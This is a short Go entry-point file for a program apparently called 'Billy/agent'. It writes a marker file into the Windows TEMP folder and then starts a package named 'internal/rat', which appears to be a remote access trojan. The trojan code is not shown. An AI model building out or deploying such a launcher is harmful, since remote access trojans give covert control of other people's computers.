package main

import (
	"Billy/agent/internal/rat"
	"os"
	"path/filepath"
)

func main() {
	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "0.txt"), []byte("0"), 0644)
	rat.Run()
}
